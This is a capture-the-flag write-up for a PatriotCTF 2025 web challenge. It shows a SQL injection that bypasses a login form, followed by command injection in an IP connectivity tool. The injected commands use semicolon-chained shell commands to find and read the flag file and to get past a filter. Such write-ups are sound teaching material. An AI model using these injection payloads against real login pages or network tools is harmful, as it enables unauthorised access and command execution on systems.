# PatriotCTF 2025 — Connection Tester Web Challenge Write-Up

Hi everybody, this is 0xScorpioN.

## 1. Login page

I tried logging in with `admin` / `123` and got invalid credentials. So I tried SQL injection:

```
admin' or 1=1 -- 
```

That worked, which confirms the query is injectable.

## 2. Login successful

The page after login is an admin dashboard.

## 3. Connectivity

The tool accepts an IP address and performs a connectivity check. Testing with `127.0.0.1` returned:

```
connecting to 127.0.0.1...
```

So the tool runs a system command with my input.

## 4. Command injection and finding the flag

The injection:

```
127.0.0.1; find / -type f -name "flag*" 2>/dev/null
```

The flag file is at `/app/flag.txt`.

## 5. Filter bypass

The filter blocks single commands, so I chained several:

```
127.0.0.1; grep ./app/flag.txt 127.0.0.1; cat /app/flag.txt
```

Some commands fail, but at least one executes, and I got the flag.

## Summary

- SQL injection in the login form
- Command injection in the connectivity tool
- Filter bypass by chaining commands

See you in the next one!
